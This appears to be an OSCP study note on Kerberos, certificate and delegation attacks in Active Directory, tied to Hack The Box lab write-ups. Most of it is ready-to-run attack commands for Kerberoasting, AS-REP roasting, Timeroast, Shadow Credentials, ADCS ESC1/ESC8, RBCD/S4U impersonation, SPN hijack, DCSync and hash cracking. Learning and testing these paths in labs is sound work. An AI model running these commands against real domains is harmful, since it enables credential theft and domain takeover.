---
title: Kerberos, certificates, and delegation
description: Recognize and validate common AD ticket, certificate, and delegation paths
tags:
  - oscp
  - techniques
  - active-directory
  - kerberos
  - adcs
  - delegation
  - impacket
  - certipy
  - rubeus
---
 
# Kerberos, certificates, and delegation
 
> **Tool choice.** NetExec can support LDAP inventory, while ticket, delegation and certificate validation need the specialized tools referenced below.
 
## How Kerberos works (primer)
 
Ticket-based network authentication where a trusted third party, the **KDC** (Key Distribution Center, a DC role), vouches between a **Client** and a **Service**. If Kerberos is unavailable, Windows falls back to NTLMv1/NTLMv2 unless that is explicitly disabled.
 
```text
NXC quick reference: nxc ldap --help
1. AS-REQ   Client  --> AS   request a TGT (proves identity via pre-auth)
2. AS-REP   Client  <-- AS   Ticket Granting Ticket (TGT)
3. TGS-REQ  Client  --> TGS  present TGT, ask for a Service Ticket for an SPN
4. TGS-REP  Client  <-- TGS  Service Ticket (ST)
5. AP-REQ   Client  --> SS   present ST to the Service Server -> access granted
```
 
This flow is why the attacks below exist: **AS-REP roasting** abuses step 2 when pre-auth is off, **Kerberoasting** abuses step 4 (the ST is encrypted with the service account's key). Kerberoasting targets **user** service accounts — their passwords are human-set and crackable; **computer/gMSA** account passwords are random and effectively uncrackable.
 
## First checks
 
- Synchronize time or document the offset before troubleshooting tickets.
- Establish the realm, DC FQDN/IP, DNS resolution, SPN, account type, and ticket cache in use.
- Distinguish a password, NT hash, TGT, service ticket, certificate, and private key; each has different scope.
- Validate the ticket or certificate against the intended service before building the next step.
 
## CLI — check the current Windows session
 
Run these commands in Windows PowerShell as the user whose sign-in you are reviewing. They read the local ticket cache, clock status and personal certificate store.
 
```powershell
klist tickets
w32tm /query /status
Get-ChildItem -Path Cert:\CurrentUser\My |
    Sort-Object NotAfter |
    Format-Table Subject, Issuer, NotBefore, NotAfter -AutoSize
```
 
- In [klist](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/klist), compare the client, service name and expiry with the failed sign-in.
- In `w32tm`, check the time source and last successful synchronization. A stale sync warrants a separate clock check.
- In the [certificate list](https://learn.microsoft.com/en-us/windows-server/identity/ad-cs/inspect-certificates-manage-certificate-stores), check whether the sign-in fell within the certificate’s validity period. An empty user store says nothing about the computer’s store.
 
## Technique map
 
| Signal                                   | Direction          | Proof required                                                                              |
|------------------------------------------|--------------------|---------------------------------------------------------------------------------------------|
| User SPN with crackable service account  | Kerberoasting      | SPN, requested ticket, offline result, and usable account access                            |
| Machine-account time material            | Timeroast          | Machine identity, recovered secret, TGT, and permitted service                              |
| Readable gMSA password                   | gMSA retrieval     | Principals allowed to read it and a service where the hash works                            |
| Writable `msDS-KeyCredentialLink`        | Shadow Credentials | Exact target write, PKINIT result, recovered key/hash, and restored attribute               |
| Vulnerable certificate template          | ADCS abuse         | Enrollment rights, EKU/SAN/subject settings, CA path, and certificate authentication result |
| Resource-based or constrained delegation | S4U/RBCD           | Delegation edge, SPN/service, impersonated identity, and ticket use                         |
| Writable SPN plus delegation             | SPN hijack         | Original and new SPNs, duplicate avoidance, ticket service, and cleanup                     |
| Replication rights on a DC               | DCSync             | Exact replication right and least-privileged account/hash requested                         |
 
Use [[OSCP/Reference/Active-Directory|AD reference]] for commands and [[OSCP/Reference/Credentials|credentials reference]] for material handling.
 
## CLI — commands by technique
 
> **Placeholders:** `DOMAIN` = `domain.local`, `DC` = DC host/IP, `attacker`/`PASS` = your creds, `victim`/`svc$` = targets. Swap `-p PASS` for `-H <nthash>` to pass-the-hash.
 
### Kerberoasting (step 4 — crackable user service accounts)
```bash
GetUserSPNs.py DOMAIN/attacker:PASS -dc-ip DC -request -outputfile kerb.txt
nxc ldap DC -u attacker -p PASS --kerberoasting kerb.txt
```
```powershell
Rubeus.exe kerberoast /nowrap /outfile:kerb.txt
```
Crack: `hashcat -m 13100 kerb.txt wordlist` (RC4) or `-m 19600/19700` for AES tickets.
 
### AS-REP roasting (step 2 — accounts with pre-auth disabled)
```bash
GetNPUsers.py DOMAIN/ -usersfile users.txt -no-pass -dc-ip DC -format hashcat -outputfile asrep.txt
nxc ldap DC -u attacker -p PASS --asreproast asrep.txt
```
Crack: `hashcat -m 18200 asrep.txt wordlist`.
 
### Timeroast (unauthenticated — machine-account secrets via SNTP)
```bash
python3 timeroast.py DC -o timeroast.hashes
```
Crack: `hashcat -m 31300 timeroast.hashes wordlist`. Recovered secret → `getTGT.py` as the computer account.
 
### gMSA retrieval (read `msDS-ManagedPassword`, no cracking)
The password is random/uncrackable — you *read* the blob and use the derived **NT hash** directly.
```bash
nxc ldap DC -u attacker -p PASS --gmsa
python3 gMSADumper.py -u attacker -p PASS -d DOMAIN
```
```powershell
# DSInternals
$b = (Get-ADServiceAccount 'gmsa$' -Properties msDS-ManagedPassword).'msDS-ManagedPassword'
ConvertFrom-ADManagedPasswordBlob $b
```
 
### Shadow Credentials (writable `msDS-KeyCredentialLink`)
```bash
certipy-ad shadow auto -u attacker@DOMAIN -p PASS -account victim
pywhisker.py -d DOMAIN -u attacker -p PASS --target victim --action add
```
```powershell
Whisker.exe add /target:victim
Rubeus.exe asktgt /user:victim /certificate:cert.pfx /password:PFXPASS /getcredentials /nowrap
```
Restore the attribute afterward (`--action remove` / `Whisker remove`).
 
### ADCS abuse (Certipy — ESC1/ESC8 shown)
```bash
certipy-ad find -u attacker@DOMAIN -p PASS -dc-ip DC -vulnerable -stdout
# ESC1 — template allows attacker-supplied SAN:
certipy-ad req -u attacker@DOMAIN -p PASS -dc-ip DC -ca CA-NAME -template VulnTemplate -upn administrator@DOMAIN
certipy-ad auth -pfx administrator.pfx -dc-ip DC          # → TGT + NT hash
# ESC8 — relay HTTP enrollment to the CA:
certipy-ad relay -target http://CA-HOST/certsrv/ -template DomainController
```
```powershell
Certify.exe find /vulnerable
Certify.exe request /ca:CA-HOST\CA-NAME /template:VulnTemplate /altname:administrator
```
 
### S4U / constrained delegation
```bash
getST.py -spn cifs/target.DOMAIN -impersonate Administrator -dc-ip DC 'DOMAIN/svc$:PASS'
```
```powershell
Rubeus.exe s4u /user:svc$ /rc4:<hash> /impersonateuser:Administrator /msdsspn:cifs/target.DOMAIN /ptt
```
 
### RBCD (resource-based constrained delegation)
```bash
addcomputer.py -computer-name 'EVIL$' -computer-pass 'Comp123!' -dc-ip DC 'DOMAIN/attacker:PASS'
rbcd.py -delegate-from 'EVIL$' -delegate-to 'TARGET$' -action write 'DOMAIN/attacker:PASS'
getST.py -spn cifs/target.DOMAIN -impersonate Administrator -dc-ip DC 'DOMAIN/EVIL$:Comp123!'
```
See [[OSCP/06-Active-Directory/02-AD-Identity-and-ACL-Abuse|ACL abuse]] for how you get the write in the first place.
 
### SPN hijack (writable `servicePrincipalName` + delegation)
```bash
bloodyAD --host DC -d DOMAIN -u attacker -p PASS set object victim servicePrincipalName -v 'cifs/fake.DOMAIN'
```
Avoid duplicate SPNs, request the ticket, then clear the SPN to clean up.
 
### DCSync (replication rights on the DC)
```bash
secretsdump.py -just-dc DOMAIN/attacker:PASS@DC
secretsdump.py -just-dc-user krbtgt DOMAIN/attacker:PASS@DC
```
Full detail: [[OSCP/06-Active-Directory/12-DCSync|DCSync]].
 
## Ticket handling & cracking reference
 
**Get / use tickets**
```bash
getTGT.py DOMAIN/user:PASS -dc-ip DC            # TGT from password
getTGT.py DOMAIN/user -hashes :NTHASH -dc-ip DC # overpass-the-hash / pass-the-key
export KRB5CCNAME=user.ccache                    # then any -k -no-pass tool
ticketConverter.py ticket.kirbi ticket.ccache   # convert either direction
```
```powershell
Rubeus.exe asktgt /user:user /rc4:NTHASH /nowrap
Rubeus.exe tgtdeleg /nowrap                      # usable TGT for current user, no creds
Rubeus.exe ptt /ticket:ticket.kirbi
```
 
**Hashcat modes**
| Material | Mode |
|---|---|
| Kerberoast (RC4 TGS) | `13100` |
| Kerberoast (AES128 / AES256) | `19600` / `19700` |
| AS-REP roast | `18200` |
| Timeroast (SNTP) | `31300` |
| NTLM | `1000` |
 
## HTB examples
 
- [[Writeups/HTB-Machines/Pirate-Writeup|Pirate]]: Timeroast → gMSA retrieval → RBCD/NTLM relay → constrained delegation → SPN hijack → DCSync.
- [[Writeups/HTB-Machines/Logging-Writeup|Logging]]: Protected Users required Kerberos setup; Shadow Credentials yielded an NT hash, then ADCS supplied a trusted WSUS certificate.
- [[Writeups/HTB-Machines/Checkpoint-Writeup|Checkpoint]]: `tgtdeleg` produced a TGT, then a dMSA/BadSuccessor path exposed the `svc_deploy` key.
- [[Writeups/HTB-Machines/theFrizz-TGT|theFrizz TGT notes]]: focused ticket acquisition, cache handling, and verification.
- [[Writeups/HTB-Machines/NanoCorp-Writeup|NanoCorp]]: clock skew and WinRM over TLS mattered after an ACL-based password transition.
 
## Troubleshooting order
 
1. DNS/name resolution.
2. Clock and realm configuration.
3. Account format and authentication type.
4. Ticket cache and service SPN.
5. Authorization on the destination service.
 
Do not change all five at once; the error boundary is part of the evidence.
 
